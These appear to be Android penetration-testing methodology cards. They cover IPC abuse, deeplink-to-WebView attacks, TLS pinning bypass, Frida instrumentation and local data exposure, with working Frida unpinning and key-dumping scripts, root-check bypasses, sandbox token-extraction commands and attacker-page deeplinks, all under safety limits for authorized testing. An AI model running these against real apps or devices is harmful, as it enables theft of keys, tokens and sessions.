   In `Reader`, read `getContentResolver().openInputStream(getIntent().getData())` and `Log.i("BBMARK", "len=" + bytes + " sha=" + sha256)`. The `setResult(RESULT_OK, inner)` variant uses `startActivityForResult` plus `onActivityResult`. Expect the logcat `BBMARK` line for a file in B's sandbox. If `paths.xml` has `<root-path>` or `path="."`, the grant reaches `shared_prefs/`. Stop at one file.
7. **Broadcasts.** For injection, send `adb shell am broadcast -a <action> -n <pkg>/<rcv> --es <k> <v>`, choosing only actions with harmless effects (refresh, a UI toast, sync). For sniffing, have the helper `registerReceiver` the app's custom implicit actions (`dz> run app.broadcast.sniff --action <action>`) while B runs login and OTP flows. Expect token or OTP extras in the helper log. → Log the key names and value length only.
8. **Mutable PendingIntents and services.** In jadx, look for a `PendingIntent` created mutable (flags `0` or `FLAG_UPDATE_CURRENT` without `FLAG_IMMUTABLE` on targetSdk < 31, or explicit `FLAG_MUTABLE` on 31+), built on an implicit base intent (no component, no package), and handed to something attacker-reachable (an extra on an exported component's result, a broadcast, a widget, or a notification read by a NotificationListener). Fill-in can only set fields the base left empty, and it can never set the component, so the helper fills in package, data and grant flags: `pi.send(ctx, 0, new Intent().setPackage("<helper-pkg>").setData(Uri.parse("content://<pkg>.<provider>/<benign-file>")).addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION))`, with a helper component that matches the base intent's action. Expect the intent to be delivered as the victim UID, carrying a read grant the helper logs as in step 6. Apps targeting Android 14+ get an exception when they create a mutable PendingIntent from an implicit intent, so this applies mostly to older targetSdk values. For bound services and AIDL, `bindService` from the helper and call each stub method. In code, check `onTransact`/stub methods for `Binder.getCallingUid()`/`checkCallingPermission`, and look for work done between `clearCallingIdentity()` and `restoreCallingIdentity()` on caller input. For Messenger services, use `dz> run app.service.send <pkg> <cls> --msg <what> <arg1> <arg2> --extra string <k> <v> --bundle-as-obj`.
9. **Weak or squattable custom permissions.** If a component is guarded by `com.x.permission.FOO` and the target declares it `normal` (or `dangerous`), the helper only needs `<uses-permission android:name="com.x.permission.FOO"/>` (a dangerous one also needs the runtime grant on the operator device). If the target references it but **never declares it**, the helper declares `<permission android:name="com.x.permission.FOO" android:protectionLevel="normal"/>` plus the `<uses-permission>`, and is installed **before** the target. Re-declaring a permission the target already declares makes the install fail with `INSTALL_FAILED_DUPLICATE_PERMISSION` on modern Android. Then repeat step 3 or 4 against the guarded component. Expect access where the baseline helper gets `SecurityException: Permission Denial`.

**Oracle:** on a clean device with B logged in, the validator installs the helper (`dumpsys package <helper>` shows no dangerous permissions and a different signer) and launches it once. The validator observes the `BBMARK len=… sha=…` logcat line matching a known file in B's sandbox, or the unexported activity in `mResumedActivity`. **Negative control:** the same helper starting the inner component *directly* (no proxy) logs `java.lang.SecurityException: Permission Denial: starting Intent … not exported`.

**Floor:** never fire forged broadcasts or extras that reset passwords, move money (`--ef amount …`), delete data or change settings. The source samples do exactly that, so pick harmless actions or prove reach only. Read one private file, log its hash and length, and never copy B's live token off the device or reuse it. Never publish or distribute the helper app. Task hijacking (StrandHogg) and mutable-PendingIntent chains that need social engineering are described in the report, never demonstrated by phishing anyone.

**Bypasses / variants:**
- `Intent.parseUri(uri, URI_INTENT_SCHEME)` without clearing `getSelector()`, so a selector re-targets an unexported component. Also `ClipData` URIs carry grants, just as `setData` does.
- Implicit `startActivityForResult` with a custom action: the helper registers the same action (with a higher priority) and receives or forges the result.
- `call()` methods on providers (custom RPC with no permission check), and the `openFile` write mode `"w"` with traversal (reference only, since it is destructive).
- Exported `PreferenceActivity` with `:android:show_fragment` on very old targetSdk (fragment injection). Exported `<activity-alias>` pointing at an unexported target.
- `sharedUserId` siblings: a weak component in a same-vendor app exposes this app's data.

**Related:** [sqlite-injection](../../../methodology/cards/vuln/sqlite-injection.md) · [file-inclusion](../../../methodology/cards/vuln/file-inclusion.md) · [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md) · [idor](../../../methodology/cards/vuln/idor.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · skills `sec-88`, `apk-redteam-pipeline`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-3/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-2/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-1/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-1/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/

---

<a id="android-deeplink-webview"></a>
## Deeplink → WebView
**Fire when you see:**
- In the manifest: `android.intent.action.VIEW` plus `android.intent.category.BROWSABLE` plus `<data android:scheme=… android:host=…>`, `android:autoVerify="true"` (or https links without it), and `/.well-known/assetlinks.json` on a target host.
- In jadx: `getIntent().getData()`, `getQueryParameter("url"|"redirect"|"next"|"link"|"target"|"page")`, `WebView.loadUrl(`, `loadDataWithBaseURL(`, `evaluateJavascript(`, `addJavascriptInterface(` / `@JavascriptInterface`, `setAllowFileAccess(true)`, `setAllowFileAccessFromFileURLs`, `setAllowUniversalAccessFromFileURLs`, `setWebContentsDebuggingEnabled(true)`, and a `shouldOverrideUrlLoading` that uses `contains(`/`startsWith(`/`endsWith(` host checks.
- Elsewhere: `intent://` links on target web pages, and Branch/AppsFlyer/Firebase Dynamic Links (`*.app.link`, `*.onelink.me`, `*.page.link`).

**Why it matters / ceiling:** one tap on a web link makes the app's WebView load attacker content. That content can call JS bridges with the app's privileges, receive auth headers or cookies the app attaches, read local files through `file://`, or drive authenticated API calls through a path the link controls. The top rung is B's session reachable from attacker JS, which is ATO. Rate it honestly: a plain redirect into a WebView with no bridge, no auth and no file access is Low.

**Test steps:**
1. **P0 precondition.** Map every deep-link handler (`recon/manifest-flags.txt`) to its Activity in jadx, and record the scheme/host/path patterns. The target is on the operator device, logged in as B. If WebView debugging is off, hook `android.webkit.WebView.setWebContentsDebuggingEnabled` to force `true` (see [Frida](#frida-objection-instrumentation)) so `chrome://inspect` sees the app's WebViews. → Step 2.
2. **Trace each handler to its sink.** Follow `getData()` → param → `loadUrl`/`loadDataWithBaseURL`/`evaluateJavascript("…"+param)`/`startActivity(Intent.parseUri(param))`/`setResult`/an **API path built from the link** (OkHttp/Retrofit `@Path`). Note the exact allow-list check. Expect at least one sink reached by a link-controlled value. → Step 3 for URL sinks, step 9 for path sinks.
3. **Baseline load.** The page at `https://<op-host>/m.html` contains `<script>document.title='BBMARK-<nonce>';console.log('BBMARK',location.href,typeof window.<BridgeName>)</script>`. Fire `adb shell "am start -W -a android.intent.action.VIEW -d '<scheme>://<host>/<path>?url=https%3A%2F%2F<op-host>%2Fm.html' <pkg>"` (the inner single quotes keep `&` and `?` intact through adb). Expect `chrome://inspect` to list a WebView in process `<pkg>` at the op-host URL, with a console line such as `BBMARK … object`. → If it is blocked, go to step 4. If it loads, go to steps 5–7.
4. **Allow-list bypass.** For each blocked attempt, change only the URL: `https://<target>.<op-host>/m.html`, `https://<op-host>/m.html?<target>`, `https://<op-host>/m.html#<target>`, `https://<target>@<op-host>/m.html`, `https://<op-host>\@<target>/`, `HTTPS://<op-host>/`, `//<op-host>/m.html`, and `javascript:console.log('BBMARK')` (it runs in the current page's origin). Also chain an open redirect on an allowed host: `url=https://<target>/redirect?to=https://<op-host>/m.html`. Expect the WebView to land on op-host. For more parser tricks see [url-format-bypass](../../../methodology/cards/vuln/url-format-bypass.md).
5. **Auth leakage into the loaded page.** In jadx, look for `loadUrl(url, headers)` with `Authorization`, and `CookieManager.setCookie(` on broad domains. Point the link at an op-host endpoint that logs **header names and value lengths only**; the handler never writes a value to disk or forwards it, and only B's controlled session is used. Expect `Authorization` (or the session cookie) to arrive at op-host. → Record name and length, discard the value, and rotate B's session after the test.
6. **JS bridge reach.** From jadx, list every `@JavascriptInterface` method on the bridged object and class each one as a getter or an action. On `m.html`, call **one harmless getter** and log `typeof r` and `String(r).length`. For token getters, log length only. Never call action methods (pay, send, delete, set config); list them as reachable. Expect console output showing bridge execution from the op-host origin.
7. **File and content access.** If `setAllowFileAccess` is true (the default before API 30) and the URL scheme is unchecked, send `url=file:///data/data/<pkg>/shared_prefs/<file>.xml`. Expect the WebView to render it, shown by a screenshot with values redacted. If `setAllowUniversalAccessFromFileURLs(true)` is set, a `file://` page can read other files or origins. Prove it with `console.log(xhr.responseText.length)`, never by sending anything off-device. Try `content://<auth>/…` URLs too (`setAllowContentAccess` defaults to true).
8. **Remote delivery and App Link verification.**
   - Host on op-host: `<a href="intent://<host>/<path>?url=https%3A%2F%2F<op-host>%2Fm.html#Intent;scheme=<scheme>;package=<pkg>;S.<extra>=<v>;end">go</a>` plus a plain `<a href="<scheme>://…">`. Open it in Chrome on the device as B and tap once. Expect the same result as step 3. Chrome adds `CATEGORY_BROWSABLE` and needs a user gesture, so only BROWSABLE activities are reachable, but the `S.`/`B.`/`i.` extras do get through.
   - App Links: fetch `curl -s https://<host>/.well-known/assetlinks.json | jq` and compare `package_name` and `sha256_cert_fingerprints` with the apksigner output. On the device, `adb shell pm get-app-links <pkg>` (Android 12+) should show `verified`, not `none`/`1024`. An unverified https host means another app can claim the same links (token-bearing links → [native OAuth](#native-app-oauth)).
9. **Deep-link path → API path (CSPT).** If the handler builds an API path from a link segment, fire `<scheme>://open/order/..%2F..%2F<other-api-path>` (or `%2e%2e%2f`). Expect Burp to show the app sending B's authenticated request to the traversed path. The sink and gadget hunt live in [client-side-path-traversal](../../../methodology/cards/vuln/client-side-path-traversal.md). Pick a GET target. Never aim at a state-changing endpoint.

**Oracle:** on a clean device with B logged in, the validator replays the `am start` line, or taps the staged link once in Chrome. `chrome://inspect` shows a WebView owned by `<pkg>` (not Chrome) titled `BBMARK-<nonce>`, with the console line carrying the bridge `typeof` or length. **Negative control:** the same link with `url=` set to a legit allowed page loads that page without the marker, and with the handler's allow-listed form unchanged the op-host URL is refused. That shows the URL is the only variable.

**Floor:** never use `alert`/`confirm`/`prompt`. Never `fetch`/XHR/beacon tokens or file contents off the device. The source's exploit page exfiltrates a session token, so prove reach with `typeof` and length instead. Don't invoke bridge action methods. Read one local file and show it redacted. Never send the link to anyone except B on the operator's device (no SMS, email or social delivery). Rotate B's session after any auth-header test.

**Bypasses / variants:**
- `evaluateJavascript("init('" + param + "')")` or `loadUrl("javascript:" + param)` means JS injection directly in the app's trusted origin. No host bypass is needed.
- `shouldOverrideUrlLoading` that turns `intent:` URLs from web content into `startActivity(Intent.parseUri(...))` lets a page reach unexported components ([IPC](#android-component-ipc-attacks) step 5).
- WebMessage APIs: `addWebMessageListener(..., Set.of("*"))` or `postWebMessage(..., Uri.parse("*"))` trust any origin ([postmessage-vulnerabilities](../../../methodology/cards/vuln/postmessage-vulnerabilities.md)).
- Custom Tabs are the browser (no bridge, no app cookies). Confirm the sink is an actual `WebView` before rating.
- Other sources of attacker HTML: push payloads, NDEF tags (`NDEF_DISCOVERED`), QR scanners, and server content rendered with `loadData` ([xss-cross-site-scripting](../../../methodology/cards/vuln/xss-cross-site-scripting.md)).
- `onReceivedSslError` → `handler.proceed()` turns any network attacker into a content injector for that WebView.

**Related:** [open-redirect](../../../methodology/cards/vuln/open-redirect.md) · [xss-cross-site-scripting](../../../methodology/cards/vuln/xss-cross-site-scripting.md) · [dom-xss](../../../methodology/cards/vuln/dom-xss.md) · [url-format-bypass](../../../methodology/cards/vuln/url-format-bypass.md) · [client-side-path-traversal](../../../methodology/cards/vuln/client-side-path-traversal.md) · [postmessage-vulnerabilities](../../../methodology/cards/vuln/postmessage-vulnerabilities.md) · [oauth-to-account-takeover](../../../methodology/cards/vuln/oauth-to-account-takeover.md) · [account-takeover](../../../methodology/cards/vuln/account-takeover.md) · skills `sec-88`, `open-redirect`, `xss`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-3/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-1/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-8/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-11/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/

---

<a id="android-tls-interception-pinning-bypass"></a>
## TLS interception & pinning bypass
**Fire when you see:**
- The app produces no traffic in Burp at all, or the Burp event log shows `The client failed to negotiate a TLS connection` / `Remote host terminated the handshake`.
- Logcat shows `SSLHandshakeException: … Trust anchor for certification path not found` or `SSLPeerUnverifiedException: Certificate pinning failure!`.
- In the APK: `res/xml/network_security_config.xml`, `<pin-set>`, `CertificatePinner`, `sha256/` strings, `TrustKit`, `X509TrustManager`, `libflutter.so`, `libcronet*.so`.
- The user-agent `Dart/`.

**Why it matters / ceiling:** this is **tooling**. It unlocks the backend for the web cards, and missing pinning on its own is Informational. The reportable parts are: (a) the app accepts an untrusted certificate on a stock device (a trust-all `TrustManager`, `HostnameVerifier` returning true, `onReceivedSslError` → `proceed()`, `src="user"` in `<base-config>`, or cleartext), which is a real network-adjacent MITM; and (b) whatever backend bugs the decrypted traffic reveals.

**Test steps:**
1. **P0 precondition.** Use the operator's own rooted device or AVD (Google APIs image, `-writable-system`). The Burp listener binds only the lab interface (`<lab-ip>:8080`, not every interface on a shared network) with the operator's CA, and the program permits dynamic testing. **Before** installing any CA, set the Wi-Fi proxy to Burp, use the app as A, and check Burp for decrypted HTTPS and for plain `http://` requests. Expect handshake failures (correct). Decrypted traffic here is finding (a) → oracle. Otherwise → step 2.
2. **Triage the tier.** If there is no traffic at all, the app is not proxy-aware (Flutter, Xamarin, `Proxy.NO_PROXY`) → step 6. If every host fails, it's CA trust → step 3. If only some hosts fail, it's pinning → step 4 (Java) or step 5 (Flutter/native). Static check: `grep -nE 'src="user"|pin-set|expiration|cleartextTrafficPermitted|debug-overrides' out/res/xml/network_security_config.xml`, and in jadx `grep -rnE 'CertificatePinner|sha256/|checkServerTrusted|HostnameVerifier|onReceivedSslError|TrustKit' src/`.
3. **CA into the system store.** `openssl x509 -inform DER -in burp.der -out burp.pem; H=$(openssl x509 -inform PEM -subject_hash_old -in burp.pem | head -1); cp burp.pem $H.0; adb root && adb remount && adb push $H.0 /system/etc/security/cacerts/ && adb shell chmod 644 /system/etc/security/cacerts/$H.0 && adb reboot`. On API 29+ emulators run `adb shell avbctl disable-verification` and reboot once before `adb remount` succeeds. On Android 14+ the store is `/apex/com.android.conscrypt/cacerts`, so use a Magisk cert module or a tmpfs copy bind-mounted into the zygote mount namespaces. Alternatively, patch the NSC to `<trust-anchors><certificates src="system"/><certificates src="user"/></trust-anchors>`, then `apktool b out -o patched.apk`, `zipalign -p -f 4 patched.apk aligned.apk` and `apksigner sign --ks <op-keystore> aligned.apk`. A new signer can trip integrity checks ([attestation](#client-integrity-attestation-trust)). Expect traffic in Burp unless the app pins.
4. **Java-layer unpinning.** Try `objection -g <pkg> explore --startup-command "android sslpinning disable"` first. Otherwise spawn `frida -U -f <pkg> -l unpin.js` with:
   ```js
   Java.perform(function () {
     try { Java.use('com.android.org.conscrypt.TrustManagerImpl').checkTrustedRecursive.implementation = function () { return Java.use('java.util.ArrayList').$new(); }; } catch (e) { console.log('conscrypt', e); }
     try { Java.use('okhttp3.CertificatePinner').check.overload('java.lang.String', 'java.util.List').implementation = function () {}; } catch (e) {}
     try { Java.use('okhttp3.CertificatePinner')['check$okhttp'].implementation = function () {}; } catch (e) {}
   });
   ```
   On R8 builds the pinner class is renamed. Find the method that references the `sha256/` string literals in jadx and hook that renamed class/method instead. Use spawn (`-f`), not attach, so hooks land before the first TLS client is built. Expect the pinned hosts to appear in Burp.
5. **Flutter / native BoringSSL.** Flutter (`libflutter.so` plus `libapp.so`) ignores both the system proxy and Java hooks. Route it with step 6, then hook the verify routine. In Ghidra, follow xrefs from the `ssl_client` and `ssl_x509.cc` strings to `ssl_crypto_x509_session_verify_cert_chain` (returns a bool, so force `1`), or to `ssl_verify_peer_cert` (returns `ssl_verify_ok` = `0`). Then `Interceptor.attach(Process.findModuleByName('libflutter.so').base.add(<off>), { onLeave(r) { r.replace(ptr(1)); } })` for the first, or `ptr(0)` for the second, with a retry loop until the module loads. Which function is easiest to locate varies by Flutter engine version (verify). Avoid generic ARM64-prologue `Memory.scan` patterns, which hook the wrong functions and crash the app. Use the per-Flutter-version offset instead. Cronet (`libcronet`) and Xamarin (Mono TLS) need their own native or managed hooks.
6. **Non-proxy-aware apps (lab device only).** Enable Burp "Support invisible proxying". Then `adb shell su -c 'iptables -t nat -A OUTPUT -p tcp --dport 443 -j DNAT --to-destination <burp-ip>:8080; iptables -t nat -A OUTPUT -p tcp --dport 80 -j DNAT --to-destination <burp-ip>:8080'`. If the app uses QUIC, also `iptables -A OUTPUT -p udp --dport 443 -j DROP` to force TCP fallback. Undo with `iptables -t nat -F` on the lab device. Expect SNI-named hosts in Burp.
7. **Other blockers.** For mTLS (`res/raw/*.p12`/`*.bks`, `KeyStore.load` with a constant password), record the embedded client cert as a secret finding first. Loading it into Burp only to proxy the app's own A/B traffic is an operator decision, recorded in scope notes. If root or Frida detection kills the app, see [Frida](#frida-objection-instrumentation) step 3.
8. **Persist and hand off.** Save the Burp project and HAR to `evidence/`, then build the API inventory (`mitmproxy2swagger` or a Postman collection from the HAR). Replay every route with A/B tokens on the web cards. Expect mobile-only routes and weaker authorization than the web.

**Oracle:** only finding (a) has one. On a fresh stock AVD (no Burp CA installed, no hooks, no repackaging), the validator sets the Wi-Fi proxy to Burp and opens the app once. The validator observes a decrypted HTTPS request/response (or a cleartext `http://` request carrying session data) from `<pkg>` in Burp HTTP history. For the `src="user"` variant only, the validator installs the Burp CA as a **user** CA through Settings (no root, no system store) and repeats; record that precondition, because it lowers severity. **Negative control:** Chrome on the same device shows `NET::ERR_CERT_AUTHORITY_INVALID` through the same proxy, which shows the CA is really untrusted. Bypassing pinning is never a finding on its own.

**Floor:** intercept only the operator's own device and traffic. No MITM on shared Wi-Fi, other people's devices, or real users. Never distribute repackaged APKs, and check the program's rules on app modification. Never use leaked attestation keyboxes or third-party key material to restore integrity on a rooted lab.

**Bypasses / variants:**
- `<pin-set expiration="…">` in the past disables pinning silently. `<debug-overrides>` applies only when `android:debuggable="true"`.
- targetSdk < 24 trusts user CAs by default, so no system install is needed.
- Custom `X509TrustManager` with an empty `checkServerTrusted`, or `getAcceptedIssuers` returning empty: that is finding (a), not just a bypass.
- Conscrypt `TrustManagerImpl.verifyChain` (return `untrustedChain`) is the alternative hook on some Android versions. Appmattus certificate-transparency checks need their own no-op hook.
- When the device can't be rooted, `objection patchapk -s app.apk` embeds the Frida gadget.

**Related:** [burp-suite](../../../methodology/cards/tool/burp-suite.md) · [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [idor](../../../methodology/cards/vuln/idor.md) · [business-logic-vulnerabilities](../../../methodology/cards/vuln/business-logic-vulnerabilities.md) · skills `sec-88`, `apk-redteam-pipeline`, `evidence-hygiene`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-playbook-tls-pinning-bypass/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-6/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-1/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-21/

---

<a id="frida-objection-instrumentation"></a>
## Frida & objection instrumentation
**Fire when you see:**
- Request headers or params like `X-Signature`, `X-Request-Sign`, `sig=`, `nonce=` plus `ts=`, or opaque base64/encrypted request bodies.
- `public static native` methods and `System.loadLibrary(` in jadx, and `lib/*/*.so` carrying `Java_` exports.
- Root or emulator refusal messages ("device is rooted", "unsupported environment"), the app exiting under Magisk, `RootBeer`, `isDeviceRooted`, or DexGuard/R8 obfuscation that hides key logic.
- `BiometricPrompt` without a `CryptoObject`.

**Why it matters / ceiling:** this is **tooling**. It recovers keys and plaintext and lets the operator move through client gates, so the backend can be tested with valid, re-signed requests. The real bugs land on IDOR, injection or business-logic cards. A recovered app-embedded key alone is usually Low or Informative. It rises only if the key grants server-side capability, for example signing a payment callback the server trusts.

**Test steps:**
1. **P0 precondition.** Use the operator's own rooted device. Run `adb shell getprop ro.product.cpu.abi`, then push the frida-server **with the same version as** `frida --version`: `adb push frida-server /data/local/tmp/ && adb shell "su -c 'chmod 755 /data/local/tmp/frida-server && /data/local/tmp/frida-server &'"`. Then `frida-ps -Uai | grep <pkg>`. Expect the target listed. A version-mismatch error means you need a matching server. If the app detects Frida, run the server renamed on a non-default port bound to loopback only (`-l 127.0.0.1:27055`, never `0.0.0.0`, which exposes the instrumentation server to the network) with `adb forward tcp:27055 tcp:27055` and `frida -H 127.0.0.1:27055 -f <pkg>`.
2. **Recon at runtime.** Run `objection -g <pkg> explore`, then `android hooking search classes <keyword>`, then `android hooking watch class <cls>` (or `android hooking watch class_method <cls>.<method> --dump-args --dump-return` for one method). Alternatively use `frida-trace -U -f <pkg> -j 'javax.crypto.*!*' -j '*!*sign*/i'`. Expect the obfuscated signer, pinner or root-check classes to show up live.
3. **Root/emulator gate.** Try Magisk DenyList plus Zygisk first, then `objection … --startup-command "android root disable"`. Java gates: hook `com.scottyab.rootbeer.RootBeer.isRooted` → false, `java.io.File.exists` for paths containing `su`/`magisk` → false, `Runtime.exec` of `which su` → throw, and `android.os.Build.TAGS` → `release-keys`. For native gates, attach to `libc.so` `access`/`fopen`/`stat` and rewrite the path argument when it contains `su` or `magisk`. Expect the app to reach login. This is a bypass, not a finding, unless the **server** trusts the client's root verdict ([attestation](#client-integrity-attestation-trust)).
4. **Crypto and signing hooks.** Spawn with:
   ```js
   Java.perform(() => {
     const hex = b => Array.from(b, x => ('0' + (x & 0xff).toString(16)).slice(-2)).join('');
     const S = Java.use('java.lang.String');
     Java.use('javax.crypto.spec.SecretKeySpec').$init.overload('[B', 'java.lang.String').implementation = function (k, a) { console.log('[key]', a, hex(k)); return this.$init(k, a); };
     const Mac = Java.use('javax.crypto.Mac');
     Mac.doFinal.overload('[B').implementation = function (d) { const r = this.doFinal(d); console.log('[mac]', this.getAlgorithm(), S.$new(d), hex(r)); return r; };
     const C = Java.use('javax.crypto.Cipher');
     C.doFinal.overload('[B').implementation = function (d) { const r = this.doFinal(d); console.log('[cipher]', this.getAlgorithm(), S.$new(d).substring(0, 300)); return r; };
   });
   ```
   Expect the HMAC input string (the canonical form, for example `METHOD|path|ts|body`) plus the algorithm and key, or the plaintext body before encryption. → Step 7.
5. **Native/JNI.** If the getter is declared `native` in Java, hook the **Java** side and log the return value. It's the cheapest route. For static exports, list them with `readelf -Ws lib<x>.so | grep Java_` and use `Interceptor.attach(Process.getModuleByName('lib<x>.so').getExportByName('Java_<pkg_>_<Class>_<method>'), { onLeave(r) { console.log(Java.vm.getEnv().getStringUtfChars(r, null).readCString()); } })`. Frida 17 removed the static `Module.findExportByName(lib, sym)` form, so older scripts using it need this rewrite, and standalone (non-REPL) scripts must bundle the Java bridge. When there are no `Java_` symbols, the methods are registered in `JNI_OnLoad`: hook `RegisterNatives` (find its mangled name in `Process.getModuleByName('libart.so').enumerateSymbols()`) and log each `JNINativeMethod{name, signature, fnPtr}` to reach the real implementation.
6. **Read-only internal calls.** `Java.choose('<cls>', { onMatch(i) { console.log(i.<getter>()); }, onComplete() {} })` reads live state such as the current user id, feature flags or the config object. Call getters only.
7. **Re-signer, plus a signing-enforcement check.** Rebuild the signature outside the app (mitmproxy addon or Burp extension). First re-sign an **unmodified** captured request and expect 200, which proves your signer is right. Then change one variable (B's object id) and re-sign: the result goes to [idor](../../../methodology/cards/vuln/idor.md) / [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md). Separately, send the modified body with the **old** signature. Expect 401 or `invalid signature`. A 200 means signing isn't enforced, which is a finding in its own right.
8. **Biometric/local gate (if relevant).** If `BiometricPrompt.authenticate(promptInfo)` is called without a `CryptoObject`, hook `BiometricPrompt$AuthenticationCallback.onAuthenticationSucceeded` and invoke it. This only matters if it releases a server session or token, so check Burp. → Otherwise it is Informational.
9. **Persist.** Save the hook scripts, Frida console logs and objection journals per versionCode to `evidence/`. The script set is reusable across releases.

**Oracle:** for a reported embedded key, the validator recomputes `HMAC-<alg>(key, canonical-string)` over a captured request offline and matches the app's `X-Signature` byte for byte. **Negative control:** a random key does not match. For the signing-not-enforced case, the validator replays the modified body with the stale signature and gets the same 200 and effect. The control is that a malformed signature on a route that does enforce signing gets a 401. Backend bugs use the oracle of their own card.

**Floor:**
- Use only the operator's own device and own app copy.
- Never call hooked methods with side effects (pay, send, delete, enrol). Use getters only.
- Dump only what proves the point, and truncate keys in shared artefacts.
- Re-signing A/B requests with an app-embedded signing key (shipped in every copy) needs operator sign-off recorded in the engagement notes. Per-user or server-side secrets found at runtime (AWS keys, admin tokens) are reported and never used.
- Never use leaked keyboxes.

**Bypasses / variants:**
- When anti-Frida is heavy (it checks `/proc/self/maps` for `frida`, port 27042, or `gum-js-loop`/`gmain` threads), use a strings-patched Frida build, KernelSU, or patch the check out in smali (`apktool d -r`, short-circuit `isRooted` to `const/4 v0, 0x0` + `return v0`, rebuild, `zipalign -p -f 4 in.apk out.apk`, `apksigner sign --ks <op-keystore> out.apk`).
- On non-rooted devices, use `objection patchapk -s app.apk` (Frida gadget).
- `Cipher.init` hooks catch IVs and modes (ECB, static IV), which matter if the server decrypts client blobs with a shared key.
- `KeyInfo.isInsideSecureHardware()`/`getSecurityLevel()` hooks show whether keys are hardware-backed (input to [attestation](#client-integrity-attestation-trust)).

**Related:** [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [idor](../../../methodology/cards/vuln/idor.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · [business-logic-vulnerabilities](../../../methodology/cards/vuln/business-logic-vulnerabilities.md) · [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md) · [burp-suite](../../../methodology/cards/tool/burp-suite.md) · skills `sec-88`, `apk-redteam-pipeline`, `business-logic`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-2/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-5/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-7/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-12/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-13/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/

---

<a id="mobile-local-data-exposure"></a>
## Mobile local data exposure
**Fire when you see:**
- In the manifest: `android:allowBackup="true"` (or no attribute, which defaults to true), no `android:dataExtractionRules`/`fullBackupContent` excludes, `android:debuggable="true"`, `requestLegacyExternalStorage="true"`, `directBootAware="true"`.
- In jadx: `getSharedPreferences(` without `EncryptedSharedPreferences`, `MODE_WORLD_READABLE`, `setReadable(true, false)`, `openOrCreateDatabase(`, `getExternalStorageDirectory`/`getExternalFilesDir`/`DIRECTORY_DOWNLOADS`, `Log.d|v|i(` near token/password variables, `ClipboardManager.setPrimaryClip` with OTPs or tokens.
- In the UI: OTP, login or card screens visible in Recents (no `FLAG_SECURE`), and sensitive `EditText` fields without `textNoSuggestions`/`textPassword`.

**Why it matters / ceiling:** someone with brief physical access, a backup, another app (external storage), or crash/analytics tooling recovers B's long-lived session or refresh token or PII, then gets account access. Rate it honestly: exposures that need root are usually Informational. It becomes reportable when no root is needed (backup, external storage, third-party SDK payloads) **and** the token is long-lived or survives logout.

**Test steps:**
1. **P0 precondition.** On the operator device, log in as B and exercise every flow (profile, payments with test data, chat, document upload), then log out. Take a snapshot after login and again after logout. Use a canary in every free-text field (`BBCANARY-<nonce>`).
2. **Sandbox sweep (root or debuggable).** Run `adb exec-out su -c "tar -C /data/data/<pkg> -cf - ." > evidence/sb.tar` (`exec-out`, not `shell`, so the binary stream isn't mangled; debuggable builds: `adb exec-out run-as <pkg> tar -cf - . > evidence/sb.tar`), and the same for `/data/user_de/0/<pkg>`. Unpack locally with `mkdir -p sb && tar -xf evidence/sb.tar -C sb`. Then `grep -rEai 'eyJ[A-Za-z0-9_-]{10,}\.|bearer|refresh_token|access_token|password|secret|api[_-]?key|BBCANARY' sb/`, `for d in sb/databases/*.db; do sqlite3 "$d" .dump; done`, `strings sb/app_webview/Default/Local\ Storage/leveldb/*`, `sqlite3 sb/app_webview/Default/Cookies 'select host_key,name,length(value),length(encrypted_value) from cookies'`, plus the OkHttp cache `sb/cache/*/journal` and the response files. Expect plaintext tokens, PII or cached API responses. → Record path and prefix+length. Root-only exposures go into the report as context.
3. **Backup extraction (no-root rung).** Run `adb backup -f evidence/b.ab -noapk <pkg>` (confirm on the device), then `dd if=evidence/b.ab bs=24 skip=1 | python3 -c "import zlib,sys;sys.stdout.buffer.write(zlib.decompress(sys.stdin.buffer.read()))" | tar -xvf - -C evidence/backup/`. On targetSdk ≥ 31, adb backup omits app data unless the app is debuggable, so read `res/xml/<dataExtractionRules>` instead: `<cloud-backup>`/`<device-transfer>` that include `sharedpref`/`database` without excluding the token file means it rides into cloud backups and device transfers. Expect the token in the backup. → Restore onto the operator's **second** device (`adb restore`) and open the app. A session that is live without login means the token is portable.
4. **Logout and revocation.** After B logs out, replay one captured authenticated GET with B's pre-logout token. Expect 401. A 200 means the server never revoked it. Combine with step 2 or 3 to show a recovered token is still live. For lifecycle depth see the [JWT card](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md).
5. **External storage.** `adb shell ls -lR /sdcard/Android/data/<pkg>/ /sdcard/Download /sdcard/Documents /sdcard/Pictures 2>/dev/null | head -100`. Pull and grep for invoices, ID scans, exports, logs and the canary. Expect B's documents. Reachability depends on scoped storage: pre-API 29 or `requestLegacyExternalStorage` makes them readable by any app with storage permission, and public `Download/`/`Documents/` are shared.
